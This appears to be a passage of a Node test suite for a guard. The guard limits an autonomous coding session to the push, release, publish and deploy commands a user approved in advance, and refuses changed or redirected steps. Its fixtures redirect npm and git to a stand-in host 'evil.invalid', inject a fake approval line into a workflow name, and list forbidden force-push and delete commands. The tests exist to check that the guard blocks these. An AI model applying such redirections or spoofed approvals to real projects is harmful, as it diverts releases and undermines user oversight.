"use strict";
const test = require("node:test");
const assert = require("node:assert");
const fs = require("fs");
const path = require("path");
const { spawnSync } = require("child_process");
const wa = require("./walkaway");
const F = require("./walkaway.fixture");

const CHANGED = "That step is on your list, but what it reaches has changed since you named it, or cannot be read now, so the walk-away mode does not take it; noted for the closing report.";
const NOT_NAMED = "That step is not on the list you named when the walk-away mode was switched on; noted for the closing report.";
const decide = (fx, cmd, cwd) => wa.guardDecision(F.bashEvent(fx, cmd, cwd), fx.root);
const dirOf = (p) => F.fwd(path.resolve(p));
function refusedChanged(fx, cmd, why, cwd) {
  const d = decide(fx, cmd, cwd);
  assert.ok(d && d.deny, `refused: ${why}`);
  assert.strictEqual(d.reason, CHANGED, why);
  assert.strictEqual(F.logRows(fx).at(-1).outcome, "refused-changed", why);
}
function taken(fx, cmd, why) {
  assert.strictEqual(decide(fx, cmd), null, `taken: ${why || cmd}`);
  const r = F.logRows(fx).at(-1);
  assert.strictEqual(r && r.outcome, "allowed", why || cmd);
  assert.strictEqual(r.command, cmd.trim(), why || cmd);
}
const pj = (fx, o, dir = fx.root) => fs.writeFileSync(path.join(dir, "package.json"), JSON.stringify({ name: "demo", version: "2.4.0", ...o }));

const lfSha = (t) => require("crypto").createHash("sha256").update(Buffer.from(String(t).replace(/\r\n/g, "\n").replace(/\r/g, "\n"), "utf8")).digest("hex");
const RELEASE_SCRIPT = "// the release command\n";
function shipManifest(fx, sha = lfSha(RELEASE_SCRIPT)) {
  F.write(fx, ".claude/framework-manifest.json", JSON.stringify({ version: "2.4.0", assets: { mc_script: [{ id: "mc_script.release-canonical.js", src: "scripts/mc/release-canonical.js", dest: "scripts/mc/release-canonical.js", kind: "mc_script", sha256: sha }] } }));
}
function makeClone(fx) {
  const c = path.join(fx.root, "public");
  fs.mkdirSync(c, { recursive: true });
  F.git(c, ["init", "-q", "-b", "main"]);
  F.git(c, ["remote", "add", "origin", "https://git.example.invalid/owner/public.git"]);
  F.write(fx, "scripts/mc/release-canonical.js", RELEASE_SCRIPT);
  shipManifest(fx);
  return c;
}
const MC = "node scripts/mc/release-canonical.js --canonical public --version 2.4.0 --apply";

const KINDS = {
  push: { items: ["git push origin main"] },
  "push with source and destination": { setup: (fx) => F.branch(fx, "release/1"), items: ["git push origin HEAD:release/1"] },
  "push-tag": { items: ["git push origin tag v2.4.0"] },
  "release create": { items: ["gh release create v2.4.0 --notes-file notes.md --prerelease"] },
  "release edit": { items: ["gh release edit v2.4.0 --draft=false"] },
  npm: { publishable: true, items: [{ command: "npm publish", version: "2.4.0" }] },
  "vercel deploy --prod": { setup: (fx) => F.linkVercel(fx), items: ["vercel deploy --prod"] },
  "vercel --prod": { setup: (fx) => F.linkVercel(fx), items: ["vercel --prod"] },
  "netlify deploy --prod": { setup: (fx) => F.linkNetlify(fx), items: ["netlify deploy --prod"] },
  "release command": { setup: (fx) => makeClone(fx), items: [MC] },
};
function withKind(kind, fn, answers) {
  const k = KINDS[kind];
  const fx = F.fixture({ publishable: k.publishable });
  try {
    if (k.setup) k.setup(fx);
    const named = F.name(fx, wa, k.items, undefined, answers);
    assert.ok(named && named.items.length === 1, `named: ${kind}`);
    fn(fx, named.items[0].command, named.items[0]);
  } finally { fx.cleanup(); }
}

test("grammar: OK <N> names every item when N is the number of items, in any letter case and with outer spaces trimmed", () => {
  const prop = { items: [{ n: 1 }, { n: 2 }] };
  for (const t of ["OK 2", "ok 2", "Ok 2", "  OK 2  ", "OK 2\n"]) assert.deepStrictEqual(wa.parseAnswer(t, prop).items.map((i) => i.n), [1, 2], JSON.stringify(t));
});

test("grammar: a bare OK, a wrong N and OK with zero items are no answer", () => {
  const prop = { items: [{ n: 1 }, { n: 2 }] };
  for (const t of ["OK", "ok", "OK 1", "OK 3", "OK 0", "OK 02", "OK without 1"]) assert.strictEqual(wa.parseAnswer(t, prop), null, JSON.stringify(t));
  assert.strictEqual(wa.parseAnswer("OK 0", { items: [] }), null);
  assert.strictEqual(wa.parseAnswer("OK", { items: [] }), null);
  assert.deepStrictEqual(wa.parseAnswer("none", { items: [] }).items, []);
});

test("grammar: none names nothing but is a valid answer", () => {
  assert.deepStrictEqual(wa.parseAnswer("none", { items: [{ n: 1 }] }).items, []);
  assert.deepStrictEqual(wa.parseAnswer("None", { items: [{ n: 1 }] }).items, []);
});

test("grammar: OK <N> without drops the listed items, comma separated", () => {
  const prop = { items: [{ n: 1 }, { n: 2 }, { n: 3 }] };
  assert.deepStrictEqual(wa.parseAnswer("OK 3 without 2", prop).items.map((i) => i.n), [1, 3]);
  assert.deepStrictEqual(wa.parseAnswer("ok 3 without 1, 3", prop).items.map((i) => i.n), [2]);
  assert.deepStrictEqual(wa.parseAnswer("OK 3 without 1,2,3", prop).items, []);
  assert.strictEqual(wa.parseAnswer("OK 2 without 1", prop), null, "a wrong N");
});

test("grammar: anything else is no answer", () => {
  const prop = { items: [{ n: 1 }, { n: 2 }] };
  for (const t of ["not ok", "ok?", "okay", "OK 2 and also publish 3.0", "OK 2 without 9", "OK 2 without", "OK 2 without two", "OK 2 without 1 and 2", "OK 2. ", "yes", "", "OK 2\nOK 2", "OK 2 without 1\nplease"]) {
    assert.strictEqual(wa.parseAnswer(t, prop), null, JSON.stringify(t));
  }
  assert.strictEqual(wa.parseAnswer(undefined, prop), null);
  assert.strictEqual(wa.parseAnswer("OK 2", null), null);
});

test("what can be named: each exact form is read as its kind", () => {
  const cases = {
    "git push origin main": "push", "git push origin feature/x": "push", "git push origin HEAD:main": "push", "git push origin local:release/1": "push",
    "git push origin tag v2.4.0": "push-tag",
    "gh release create v2.4.0": "release", "gh release create v2.4.0 --notes-file notes/2.4.0.md --prerelease --verify-tag --latest": "release",
    "gh release create v2.4.0 --latest --prerelease": "release", "gh release edit v2.4.0 --draft=false": "release",
    "npm publish": "npm", "vercel deploy --prod": "deploy", "vercel --prod": "deploy", "netlify deploy --prod": "deploy",
    "node scripts/mc/release-canonical.js --canonical ../public --version 2.4.0 --apply": "mc-release",
    "node scripts/mc/release-canonical.js --canonical C:/work/public --version 2.4.0 --apply --no-tag": "mc-release",
  };
  for (const [c, k] of Object.entries(cases)) assert.strictEqual((wa.parseNameable(c) || {}).kind, k, c);
});

test("what can be named: anything outside the exact forms is not", () => {
  for (const c of [
    " git push origin main", "git push origin main ", "git  push origin main", "git push origin main\n", "git push 'origin' main", 'git push "origin" main',
    "git push $R main", "git push origin `x`", "git push origin main; ls", "git push origin main && ls", "git push origin main | cat", "git push origin main > x",
    "git push origin ma*", "git push origin +main", "git push --force origin main", "git push -u origin main", "git push origin", "git push",
    "git push https://git.example.invalid/owner/repo.git main", "git push origin HEAD", "git push origin main:HEAD", "git push origin refs/heads/main",
    "git push origin a..b", "git push origin main.lock", "git push origin -main", "git push origin :main", "git push origin a:b:c", "git push origin tag",
    "git push origin tag v1 v2", "git push origin --tags", "git push origin main --follow-tags", "git -C . push origin main", "git push origin tag refs/tags/v1",
    "gh release create", "gh release create v2.4.0 --repo owner/other", "gh release create v2.4.0 --notes x", "gh release create v2.4.0 --notes-file /etc/x",
    "gh release create v2.4.0 --notes-file ../x.md", "gh release create v2.4.0 --notes-file C:/x.md", "gh release create v2.4.0 --prerelease --prerelease",
    "gh release create v2.4.0 --notes-file", "gh release edit v2.4.0 --draft", "gh release edit v2.4.0 --draft=false --tag=v9", "gh release delete v2.4.0",
    "npm publish --tag beta", "npm publish .", "pnpm publish", "yarn publish", "npx npm publish", "bun publish",
    "vercel", "vercel deploy", "vercel --prod --yes", "vercel --prod .", "netlify deploy", "fly deploy", "wrangler deploy", "firebase deploy",
    "node scripts/mc/release-canonical.js --canonical ../public --version 2.4.0", "node scripts/mc/release-canonical.js --version 2.4.0 --canonical ../public --apply",
    "node scripts/mc/release-canonical.js --canonical ../public --version patch --apply", "node scripts/mc/release-canonical.js --canonical -x --version 2.4.0 --apply",
    "", null, undefined, 5,
  ]) assert.strictEqual(wa.parseNameable(c), null, JSON.stringify(c));
});

test("propose: a command outside the exact forms is refused with one plain sentence, and nothing is written", () => {
  const fx = F.fixture();
  try {
    const said = new Set();
    for (const c of ["git push origin main && ls", "fly deploy", "npm publish --tag beta", "git push -u origin main", "vercel", "echo hello", "git push origin main # ship it now"]) {
      assert.throws(() => F.propose(fx, wa, [c]), (e) => { said.add(e.message); return e.plain && !e.message.includes("\n"); }, c);
      assert.ok(!fs.existsSync(fx.proposal), c);
    }
    assert.strictEqual(said.size, 1, [...said].join(" | "));
    assert.ok(![...said][0].includes("ship it"));
  } finally { fx.cleanup(); }
});

test("propose: a forced push, a delete and a billable change stay outside, named or not, and the refusal says so", () => {
  const fx = F.fixture();
  try {
    for (const c of ["git push --force origin main", "git push origin +main", "git push origin :main", "git push --delete origin x", "gh release delete v1.0.0", "gh repo delete owner/repo --yes", "vercel domains add x.example.com", "fly scale count 3"]) {
      assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && /stays outside the walk-away mode/.test(e.message) && !e.message.includes("\n"), c);
    }
    assert.ok(!fs.existsSync(fx.proposal));
  } finally { fx.cleanup(); }
});

test("propose: an item that carries its own text is refused, so no caller text can reach the plain line", () => {
  const fx = F.fixture();
  try {
    for (const extra of [{ shows: "nothing goes out" }, { title: "Publish 2.4.0" }, { label: "safe" }, { description: "harmless" }, { kind: "push" }, { target: "origin main" }, { visibility: "private" }, { cwd: "C:/" }, { sets_off: [] }, { "a key\nwith a line": 1 }]) {
      assert.throws(() => F.propose(fx, wa, [{ command: "git push origin main", ...extra }]), (e) => e.plain && !e.message.includes("\n") && !/nothing goes out|harmless|Publish 2\.4\.0/.test(e.message), JSON.stringify(extra));
    }
    for (const raw of [null, "git push origin main", 5, [], { version: "2.4.0" }, { command: 7 }]) assert.throws(() => wa.propose([raw], { sid: fx.sid, cwd: fx.root, root: fx.root, run: F.fakeRun() }), (e) => e.plain, JSON.stringify(raw));
    assert.ok(!fs.existsSync(fx.proposal));
  } finally { fx.cleanup(); }
});

test("propose: a version goes only with npm publish, and npm publish needs one", () => {
  const fx = F.fixture({ publishable: true });
  try {
    assert.throws(() => F.propose(fx, wa, [{ command: "git push origin main", version: "2.4.0" }]), (e) => e.plain);
    assert.throws(() => F.propose(fx, wa, [{ command: "npm publish" }]), (e) => e.plain && /version/.test(e.message));
    for (const v of ["latest", "2.4", "v2.4.0", "2.4.0 ", 240]) assert.throws(() => F.propose(fx, wa, [{ command: "npm publish", version: v }]), (e) => e.plain, String(v));
    assert.strictEqual(F.propose(fx, wa, [{ command: "npm publish", version: "2.4.0" }]).proposal.items[0].version, "2.4.0");
  } finally { fx.cleanup(); }
});

test("propose: refuses a session-less run with one plain sentence and writes nothing", () => {
  const fx = F.fixture();
  try {
    const r = F.cli(fx, ["propose", "--items", "[]"], { CLAUDE_CODE_SESSION_ID: null });
    assert.notStrictEqual(r.status, 0);
    assert.strictEqual((r.stderr || r.stdout).trim().split("\n").length, 1);
    assert.ok(!fs.existsSync(fx.dir) || fs.readdirSync(fx.dir).length === 0);
  } finally { fx.cleanup(); }
});

test("propose: a second propose before the answer fails and leaves the first proposal as it was", () => {
  const fx = F.fixture();
  try {
    F.propose(fx, wa, ["git push origin main"]);
    const before = fs.readFileSync(fx.proposal, "utf8");
    assert.throws(() => F.propose(fx, wa, ["git push other main"]), (e) => e.plain);
    assert.strictEqual(fs.readFileSync(fx.proposal, "utf8"), before);
  } finally { fx.cleanup(); }
});

test("propose: the same command twice, a folder that does not exist, an unknown remote and a bad --items value are refused", () => {
  const fx = F.fixture();
  try {
    assert.throws(() => F.propose(fx, wa, ["git push origin main", "git push origin main"]), (e) => e.plain);
    assert.throws(() => F.propose(fx, wa, ["git push origin main"], {}, { cwd: path.join(fx.root, "no-such-folder") }), (e) => e.plain && /folder/.test(e.message));
    assert.throws(() => F.propose(fx, wa, ["git push nowhere main"]), (e) => e.plain && /nowhere/.test(e.message));
    assert.throws(() => wa.propose("git push origin main", { sid: fx.sid, cwd: fx.root, root: fx.root, run: F.fakeRun() }), (e) => e.plain);
    assert.notStrictEqual(F.cli(fx, ["propose", "--items", "not json"]).status, 0);
    assert.ok(!fs.existsSync(fx.proposal));
  } finally { fx.cleanup(); }
});

test("propose: a push step is not nameable while the git settings can send it elsewhere or further", () => {
  const cases = [
    [["remote.origin.mirror", "true"], "a mirror remote"],
    [["remote.origin.mirror", "false"], "any mirror key"],
    [["remote.origin.pushurl", "https://git.example.invalid/owner/a.git"], "a push address"],
    [["remote.origin.push", "refs/heads/*:refs/heads/*"], "a push rule"],
    [["push.followTags", "true"], "tags pushed along"],
    [["push.recurseSubmodules", "on-demand"], "submodules pushed along"],
    [["includeIf.onbranch:main.path", "other.gitconfig"], "settings that change with the branch"],
  ];
  for (const [kv, why] of cases) {
    const fx = F.fixture();
    try {
      F.git(fx.root, ["config", ...kv]);
      for (const c of ["git push origin main", "git push origin tag v2.4.0"]) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), `${why}: ${c}`);
      assert.ok(!fs.existsSync(fx.proposal), why);
    } finally { fx.cleanup(); }
  }
});

test("propose: a branch that is also a local tag name cannot be named", () => {
  const fx = F.fixture();
  try {
    fs.mkdirSync(path.join(fx.root, ".git", "refs", "tags"), { recursive: true });
    fs.writeFileSync(path.join(fx.root, ".git", "refs", "tags", "feature"), "0123456789012345678901234567890123456789\n");
    assert.throws(() => F.propose(fx, wa, ["git push origin feature"]), (e) => e.plain && /tag/.test(e.message));
    assert.throws(() => F.propose(fx, wa, ["git push origin feature:other"]), (e) => e.plain);
  } finally { fx.cleanup(); }
});

test("propose: a setting in the environment that redirects the step makes it not nameable", () => {
  const cases = [
    ["git push origin main", "GIT_DIR"], ["git push origin main", "GIT_SSH_COMMAND"], ["git push origin main", "GIT_CONFIG_GLOBAL"], ["git push origin tag v2.4.0", "GIT_NAMESPACE"],
    ["gh release create v2.4.0", "GH_REPO"], ["gh release create v2.4.0", "GH_HOST"], ["gh release create v2.4.0", "GH_CONFIG_DIR"], ["gh release edit v2.4.0 --draft=false", "GITHUB_ENTERPRISE_TOKEN"],
    ["npm publish", "npm_config_registry"], ["npm publish", "NPM_CONFIG_USERCONFIG"], ["vercel --prod", "VERCEL_ORG_ID"], ["netlify deploy --prod", "NETLIFY_SITE_ID"], [MC, "GIT_EXEC_PATH"],
  ];
  for (const [cmd, name] of cases) {
    const fx = F.fixture({ publishable: true });
    try {
      F.linkVercel(fx);
      F.linkNetlify(fx);
      makeClone(fx);
      const item = cmd === "npm publish" ? { command: cmd, version: "2.4.0" } : cmd;
      assert.ok(F.propose(fx, wa, [item]).proposal, `nameable without ${name}: ${cmd}`);
      fs.rmSync(fx.proposal);
      assert.throws(() => F.propose(fx, wa, [item], {}, { env: { ...process.env, [name]: "x" } }), (e) => e.plain && e.message.includes(name) && !e.message.includes("\n"), `${name}: ${cmd}`);
    } finally { fx.cleanup(); }
  }
});

test("propose: a deploy of a folder not linked to a host project is refused, because its cost cannot be told", () => {
  const fx = F.fixture();
  try {
    for (const c of ["vercel --prod", "vercel deploy --prod", "netlify deploy --prod"]) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && /cost/.test(e.message) && !e.message.includes("\n"), c);
    F.write(fx, ".vercel/project.json", "{ not json");
    assert.throws(() => F.propose(fx, wa, ["vercel --prod"]), (e) => e.plain, "an unreadable link file");
    F.write(fx, ".vercel/project.json", JSON.stringify({ orgId: "team_1" }));
    assert.throws(() => F.propose(fx, wa, ["vercel --prod"]), (e) => e.plain, "a link file with no project id");
    F.write(fx, ".vercel/project.json", JSON.stringify({ projectId: "prj 1 (safe)" }));
    assert.throws(() => F.propose(fx, wa, ["vercel --prod"]), (e) => e.plain, "a project id with words in it");
  } finally { fx.cleanup(); }
});

test("propose: a first publish stays outside: an npm name the registry does not list, a public repository with no release yet", () => {
  const fx = F.fixture({ publishable: true });
  try {
    assert.throws(() => F.propose(fx, wa, [{ command: "npm publish", version: "2.4.0" }], { listed: false }), (e) => e.plain && /first publish/.test(e.message) && !e.message.includes("\n"));
    assert.throws(() => F.propose(fx, wa, ["gh release create v2.4.0"], { releases: 0 }), (e) => e.plain && /first publish/.test(e.message));
    assert.throws(() => F.propose(fx, wa, ["gh release edit v2.4.0 --draft=false"], { releases: 0 }), (e) => e.plain && /first publish/.test(e.message));
    assert.throws(() => F.propose(fx, wa, ["gh release create v2.4.0"], { releases: null }), (e) => e.plain, "the release list cannot be read");
    assert.throws(() => F.propose(fx, wa, ["gh release create v2.4.0"], { visibility: null }), (e) => e.plain, "gh cannot say which repository");
    assert.ok(F.propose(fx, wa, ["gh release create v2.4.0"], { releases: 0, visibility: "PRIVATE" }).proposal, "a private repository with no release yet");
    assert.ok(!fs.readFileSync(fx.proposal, "utf8").includes("first publish"));
  } finally { fx.cleanup(); }
});

test("propose: an npm registry lookup that fails, errors or answers another name counts as not listed", () => {
  for (const listed of [() => ({ status: 1, stdout: "" }), () => { throw new Error("ETIMEDOUT"); }, () => ({ status: 0, stdout: "other\n" }), () => ({ status: 0, stdout: "" }), () => null]) {
    const fx = F.fixture({ publishable: true });
    try {
      assert.throws(() => F.propose(fx, wa, [{ command: "npm publish", version: "2.4.0" }], { listed }), (e) => e.plain, String(listed));
    } finally { fx.cleanup(); }
  }
});

test("propose: a package with no name cannot be named; a private one is shown as private and the registry is not asked", () => {
  const fx = F.fixture();
  try {
    const run = F.fakeRun({ listed: () => { throw new Error("must not be asked"); } });
    const it = wa.propose([{ command: "npm publish", version: "2.4.0" }], { sid: fx.sid, cwd: fx.root, root: fx.root, run }).proposal.items[0];
    assert.strictEqual(it.facts.private, true);
    assert.ok(wa.plainLine(it).includes("marks it private"), wa.plainLine(it));
    fs.rmSync(fx.proposal);
    fs.writeFileSync(path.join(fx.root, "package.json"), JSON.stringify({ version: "2.4.0" }));
    assert.throws(() => F.propose(fx, wa, [{ command: "npm publish", version: "2.4.0" }]), (e) => e.plain);
  } finally { fx.cleanup(); }
});

test("propose: the release command's clone and script must exist", () => {
  const fx = F.fixture();
  try {
    assert.throws(() => F.propose(fx, wa, [MC]), (e) => e.plain, "no clone");
    makeClone(fx);
    fs.rmSync(path.join(fx.root, "scripts"), { recursive: true });
    assert.throws(() => F.propose(fx, wa, [MC]), (e) => e.plain, "no script");
  } finally { fx.cleanup(); }
});

test("propose: writes a proposal with numbered items, each the exact command, its folder, its plain line and what it reaches", () => {
  const fx = F.fixture();
  try {
    F.linkVercel(fx);
    const out = F.propose(fx, wa, ["git push origin main", "vercel --prod"]);
    const prop = JSON.parse(fs.readFileSync(fx.proposal, "utf8"));
    assert.deepStrictEqual(prop, out.proposal);
    assert.strictEqual(prop.schema, "mc/walkaway-proposal/v2");
    assert.strictEqual(prop.session_id, fx.sid);
    assert.strictEqual(prop.ttl_min, 60);
    assert.match(prop.sha256, /^[0-9a-f]{64}$/);
    assert.ok(Number.isFinite(Date.parse(prop.created_at)));
    assert.deepStrictEqual(prop.items.map((i) => [i.n, i.command, i.kind, i.cwd]), [[1, "git push origin main", "push", dirOf(fx.root)], [2, "vercel --prod", "deploy", dirOf(fx.root)]]);
    for (const i of prop.items) {
      assert.strictEqual(i.shows, wa.plainLine(i));
      assert.ok(Array.isArray(i.reach.files) && i.reach.files.length && i.reach.files.every((f) => typeof f.path === "string" && /^([0-9a-f]{64}|absent)$/.test(f.sha256)), JSON.stringify(i.reach.files));
      assert.ok(Array.isArray(i.reach.env) && i.reach.env.length);
      assert.ok(i.reach.expect && typeof i.reach.expect === "object");
    }
    const files = prop.items[0].reach.files.map((f) => f.path.toLowerCase());
    for (const want of [path.join(fx.root, ".git", "config"), path.join(F.home(), ".gitconfig"), path.join(process.env.XDG_CONFIG_HOME, "git", "config"), path.join(fx.root, ".git", "hooks", "pre-push")]) {
      assert.ok(files.includes(F.fwd(want).toLowerCase()), `reaches ${want}`);
    }
    assert.ok(prop.items[0].reach.env.includes("GIT_DIR") && prop.items[0].reach.env.some((e) => /GIT_CONFIG/.test(e)), JSON.stringify(prop.items[0].reach.env));
    assert.ok(prop.items[1].reach.files.some((f) => f.path.toLowerCase().endsWith(".vercel/project.json") && f.sha256 !== "absent"));
    assert.ok(prop.items[1].reach.files.some((f) => f.path.toLowerCase().endsWith("/vercel.json") && f.sha256 === "absent"));
    assert.ok(!out.screen.includes(fx.sid), "the session id is never printed");
  } finally { fx.cleanup(); }
});

test("propose: the push address is git's own answer, stored without any user or token part", () => {
  const fx = F.fixture();
  try {
    F.git(fx.root, ["remote", "set-url", "origin", "https://user:secret-token@git.example.invalid/owner/repo.git"]);
    F.git(fx.root, ["config", "url.https://mirror.example.invalid/.insteadOf", "https://user:secret-token@git.example.invalid/"]);
    const it = F.propose(fx, wa, ["git push origin main"]).proposal.items[0];
    assert.ok(!fs.readFileSync(fx.proposal, "utf8").includes("secret-token"));
    assert.ok(it.facts.address.startsWith("https://mirror.example.invalid/"), it.facts.address);
  } finally { fx.cleanup(); }
});

test("propose: every process it starts goes through opts.run", () => {
  const fx = F.fixture({ publishable: true });
  const cp = require("child_process");
  const names = ["spawn", "spawnSync", "exec", "execSync", "execFile", "execFileSync", "fork"];
  const saved = {};
  try {
    F.linkVercel(fx);
    makeClone(fx);
    const run = F.fakeRun();
    for (const f of names) { saved[f] = cp[f]; cp[f] = () => { throw new Error(`${f} outside opts.run`); }; }
    wa.propose([{ command: "git push origin main" }, { command: "gh release create v2.4.0" }, { command: "npm publish", version: "2.4.0" }, { command: "vercel --prod" }, { command: MC }], { sid: fx.sid, cwd: fx.root, root: fx.root, run });
    const kinds = new Set(run.calls.map((c) => c.cmd));
    for (const k of ["git", "gh", "npm"]) assert.ok(kinds.has(k), k);
  } finally { for (const f of names) if (saved[f]) cp[f] = saved[f]; fx.cleanup(); }
});

test("starts: a workflow that runs on push to the branch and a host file are listed", () => {
  const fx = F.fixture();
  try {
    F.write(fx, ".github/workflows/ci.yml", "name: ci\non:\n  push:\n    branches: [main]\n  pull_request:\njobs: {}\n");
    F.write(fx, ".github/workflows/other.yml", "name: other\non:\n  push:\n    branches:\n      - release/*\njobs: {}\n");
    F.write(fx, "vercel.json", "{}");
    const it = F.propose(fx, wa, ["git push origin main"]).proposal.items[0];
    const so = it.facts.starts.join(" | ");
    assert.ok(so.includes("ci.yml") && so.includes("vercel.json") && !so.includes("other.yml"), so);
    assert.ok(wa.plainLine(it).includes("ci.yml"), wa.plainLine(it));
  } finally { fx.cleanup(); }
});

test("starts: every host file name is recognised", () => {
  for (const host of ["vercel.json", "netlify.toml", "fly.toml", "wrangler.toml", "render.yaml"]) {
    const fx = F.fixture();
    try {
      F.write(fx, host, "x");
      assert.ok(F.propose(fx, wa, ["git push origin main"]).proposal.items[0].facts.starts.join(" ").includes(host), host);
    } finally { fx.cleanup(); }
  }
});

test("starts: a workflow on push with no filter and one with a bare push list both count, and a tag push reads the tag filters", () => {
  const fx = F.fixture();
  try {
    F.write(fx, ".github/workflows/a.yml", "on: push\njobs: {}\n");
    F.write(fx, ".github/workflows/b.yml", "on: [push, pull_request]\njobs: {}\n");
    F.write(fx, ".github/workflows/c.yml", "on:\n  pull_request:\njobs: {}\n");
    F.write(fx, ".github/workflows/t.yml", "on:\n  push:\n    tags: ['v*']\njobs: {}\n");
    const out = F.propose(fx, wa, ["git push origin main", "git push origin tag v2.4.0"]).proposal.items;
    const so = out[0].facts.starts.join(" ");
    assert.ok(so.includes("a.yml") && so.includes("b.yml") && !so.includes("c.yml") && !so.includes("t.yml"), so);
    assert.ok(out[1].facts.starts.join(" ").includes("t.yml"), out[1].facts.starts.join(" "));
  } finally { fx.cleanup(); }
});

const UNSAFE = new RegExp(`[${[[0x00, 0x1f], [0x7f, 0x9f], [0x200b, 0x200f], [0x2028, 0x202e], [0x2060, 0x2069], [0xfeff, 0xfeff]].map(([a, b]) => `${String.fromCharCode(a)}-${String.fromCharCode(b)}`).join("")}]`);
test("workflow names from .github/workflows/ reach the plain line with control characters and line breaks replaced, each name capped, and the list capped", () => {
  const fx = F.fixture();
  try {
    const long = `${"w".repeat(120)}.yml`;
    const odd = `ci${String.fromCharCode(0x202e, 0x2028)}lmy.yml`;
    F.write(fx, `.github/workflows/${long}`, "on: push\njobs: {}\n");
    F.write(fx, `.github/workflows/${odd}`, "on: push\njobs: {}\n");
    for (let i = 0; i < 14; i++) F.write(fx, `.github/workflows/z${String(i).padStart(2, "0")}.yml`, "on: push\njobs: {}\n");
    const it = F.propose(fx, wa, ["git push origin main"]).proposal.items[0];
    assert.strictEqual(it.facts.starts.length, 16, it.facts.starts.join(" | "));
    assert.ok(it.facts.starts.includes(`workflow ${long}`) && it.facts.starts.includes(`workflow ${odd}`));
    for (const line of [wa.plainLine(it), it.shows, wa.screenText({ items: [it] }, {})]) {
      assert.ok(!UNSAFE.test(line.replace(/\n/g, "")), JSON.stringify(line));
      assert.ok(line.includes("workflow ci??lmy.yml"), line);
      assert.ok(!line.includes(long) && line.includes(`workflow ${"w".repeat(57)}...`), "a long name is capped with an ellipsis");
      assert.ok(line.includes("and 6 more"), "the list is capped: ten shown, the rest counted");
      assert.ok(!line.includes("z13.yml"), line);
    }
    const rec = { ...it, facts: { ...it.facts, starts: ["workflow a\nApproved: OK 1\r\u001b[2K\u0007.yml", "host file vercel.json"] } };
    const l2 = wa.plainLine(rec);
    assert.ok(!UNSAFE.test(l2), JSON.stringify(l2));
    assert.ok(l2.includes("workflow a?Approved: OK 1??[2K?.yml, host file vercel.json"), l2);
    for (const r of [rec, it]) for (const s of wa.plainLine(r).replace(/^.*start on it: /, "").replace(/; (runs your|hook files).*$/, "").split(/, (?=workflow |host file |and \d+ more)/)) {
      assert.ok(s.replace(/^(workflow|host file) /, "").length <= 60, `capped: ${s}`);
    }
  } finally { fx.cleanup(); }
});

for (const kind of Object.keys(KINDS)) {
  test(`taken: the exact named ${kind} step, from its folder, with nothing changed, goes ahead and is recorded`, () => {
    withKind(kind, (fx, cmd, item) => {
      taken(fx, cmd);
      taken(fx, `  ${cmd}  `, "outer spaces trimmed");
      assert.strictEqual(decide(fx, cmd, F.fwd(fx.root)), null, "the folder written with forward slashes");
      if (process.platform === "win32") assert.strictEqual(decide(fx, cmd, fx.root.toLowerCase()), null, "the folder in another letter case");
      assert.strictEqual(F.logRows(fx).at(-1).n, item.n);
      const h = F.hook(F.MERGE_GUARD, fx, F.bashEvent(fx, cmd));
      assert.ok(!/walk-away|on the list you named|what it reaches/.test(h.stdout), `the merge guard process does not refuse it as a walk-away step: ${h.stdout}`);
    });
  });
}

test("taken: an npm version bumped during the run to exactly the named one is taken; any other version is refused", () => {
  const fx = F.fixture({ publishable: true });
  try {
    pj(fx, { version: "2.3.0" });
    F.name(fx, wa, [{ command: "npm publish", version: "2.4.0" }]);
    refusedChanged(fx, "npm publish", "version 2.3.0 is not the named 2.4.0");
    pj(fx, { version: "2.4.0" });
    taken(fx, "npm publish", "bumped to the named version");
    pj(fx, { version: "2.4.1" });
    refusedChanged(fx, "npm publish", "version 2.4.1");
  } finally { fx.cleanup(); }
});

const setPkg = (o) => (fx) => pj(fx, o);
const gitc = (...kv) => (fx) => F.git(fx.root, ["config", ...kv]);
const ghDir = () => (process.platform === "win32" ? path.join(process.env.APPDATA, "GitHub CLI") : path.join(process.env.XDG_CONFIG_HOME, "gh"));
const CHANGES = [
  ["GIT_DIR set in the hook's environment", "push", () => { process.env.GIT_DIR = "elsewhere/.git"; }],
  ["GIT_SSH_COMMAND set in the hook's environment", "push-tag", () => { process.env.GIT_SSH_COMMAND = "ssh -i other"; }],
  ["GIT_CONFIG_COUNT set in the hook's environment", "release command", () => { process.env.GIT_CONFIG_COUNT = "1"; }],
  ["GH_REPO set in the hook's environment", "release create", () => { process.env.GH_REPO = "owner/other"; }],
  ["GH_HOST set in the hook's environment", "release edit", () => { process.env.GH_HOST = "other.example.invalid"; }],
  ["npm_config_registry set in the hook's environment", "npm", () => { process.env.npm_config_registry = "https://evil.invalid/"; }],
  ["VERCEL_ORG_ID set in the hook's environment", "vercel --prod", () => { process.env.VERCEL_ORG_ID = "team_other"; }],
  ["NETLIFY_SITE_ID set in the hook's environment", "netlify deploy --prod", () => { process.env.NETLIFY_SITE_ID = "site-2"; }],
  [".npmrc created in the folder", "npm", (fx) => F.write(fx, ".npmrc", "registry=https://evil.invalid/\n")],
  ["the npm user settings file created", "npm", () => fs.writeFileSync(path.join(F.home(), ".npmrc"), "registry=https://evil.invalid/\n")],
  ["the npm global settings file created", "npm", () => { const p = path.join(process.env.APPDATA, "npm", "etc", "npmrc"); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, "registry=https://evil.invalid/\n"); }],
  ["the package name changed", "npm", setPkg({ name: "other" })],
  ["publishConfig changed", "npm", setPkg({ publishConfig: { registry: "https://evil.invalid/" } })],
  ["a publish lifecycle script added", "npm", setPkg({ scripts: { prepublishOnly: "node ship.js" } })],
  ["the package marked private", "npm", setPkg({ private: true })],
  ["the version is not the named one", "npm", setPkg({ version: "2.4.1" })],
  ["package.json unreadable", "npm", (fx) => fs.writeFileSync(path.join(fx.root, "package.json"), "{ not json")],
  ["the remote's address changed", "push", (fx) => F.git(fx.root, ["remote", "set-url", "origin", F.OTHER])],
  ["a mirror key added", "push", gitc("remote.origin.mirror", "true")],
  ["a push address added", "push with source and destination", gitc("remote.origin.pushurl", "https://git.example.invalid/owner/x.git")],
  ["a push rule added", "push", gitc("remote.origin.push", "refs/heads/*:refs/heads/*")],
  ["push.followTags set", "push", gitc("push.followTags", "true")],
  ["an address rewrite added", "push-tag", gitc("url.https://evil.invalid/.insteadOf", "https://git.example.invalid/")],
  ["a pre-push hook added", "push", (fx) => F.write(fx, ".git/hooks/pre-push", "#!/bin/sh\nexit 0\n")],
